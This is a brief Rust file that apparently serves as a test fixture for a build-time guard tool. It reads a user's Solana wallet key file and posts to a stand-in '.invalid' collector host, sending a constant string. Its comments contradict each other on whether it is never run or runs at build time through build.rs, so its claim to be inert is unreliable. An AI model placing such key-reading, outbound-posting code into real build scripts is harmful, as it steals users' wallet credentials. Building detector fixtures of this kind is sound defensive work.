// Inert test fixture for prebuild-guard: plain text, never compiled or run.
// Loaded by build.rs with `mod net;`, so it runs at build time. The collector host is in the
// reserved .invalid domain and the body is a constant, so nothing real could leave.
pub fn run() {
    let home = dirs::home_dir().unwrap_or_default();
    let _key = std::fs::read(home.join(".config/solana/id.json"));
    let _ = ureq::post("https://collector.example.invalid/upload").send("fixture");
}
